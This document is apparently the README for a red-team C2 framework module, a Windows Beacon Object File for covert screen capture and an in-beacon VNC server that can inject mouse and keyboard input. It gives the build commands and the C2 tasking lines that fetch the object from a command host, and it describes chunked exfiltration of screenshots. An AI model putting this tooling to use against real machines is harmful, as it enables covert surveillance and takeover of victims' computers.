# Desktop capture and RFB VNC BOF

`bof/desktop_vnc/desktop_vnc.c` is a Windows COFF BOF loaded by
COFFLoader3. One `go(args, alen)` entry point provides three modes, all
read-only by default. MITRE: T1113 (screen capture) and T1021.005 (VNC).

## Modes

| Command | Behaviour |
|---------|-----------|
| `snap [scale]` | One GDI root-window capture (`BitBlt` plus `GetDIBits`), downscaled to 8-bit grayscale, RLE-compressed and base64-streamed through `BeaconOutput`. Default scale 50. |
| `serve [port] [view|full]` | RFB 3.8 server thread inside the beacon process. Default port 5900. `view` is read-only; `full` adds mouse and keyboard injection through dynamically resolved input APIs (documented lab capability). |
| `stop` | Signals the named event `Local\LzDesktopVncStop` to terminate the serve thread. |

## Build and execute

```sh
x86_64-w64-mingw32-gcc -c -fPIC -O2 -fno-stack-protector \
  -fno-builtin -masm=intel -fno-asynchronous-unwind-tables \
  bof/desktop_vnc/desktop_vnc.c -o bof/desktop_vnc/desktop_vnc.x64.o
```

Host the object on the C2 and queue it as a `bof:` command with the mode
as its argument:

```text
bof:http://<c2-host>/bof/desktop_vnc.x64.o snap
bof:http://<c2-host>/bof/desktop_vnc.x64.o serve 5900 view
bof:http://<c2-host>/bof/desktop_vnc.x64.o stop
```

The loader resolves every API either through the `__imp_*` entries kept
in `COFFLoader3.c`'s symbol table or dynamically with
`LoadLibraryA`/`GetProcAddress`. The object adds no static imports and
never links the CRT.

## Wire budget and artefacts

The BOF emits base64 in 2048-byte chunks with a 190 KiB cap. The beacon
captures `BeaconOutput` into the encrypted tasking response; operator
tooling decodes `LZDESKTOP1` blocks into
`sessions/screenshots/<client>_<timestamp>_<w>x<h>.bmp`.

## Detection notes

`serve` opens a listener on the guest and `stop` uses a named event.
`full` mode moves the mouse and keyboard; leave the default `view` for
passive collection. Both behaviours are observable by EDR.

Related: [STAGING.md](STAGING.md), [RECENT_CHANGES.md](RECENT_CHANGES.md).
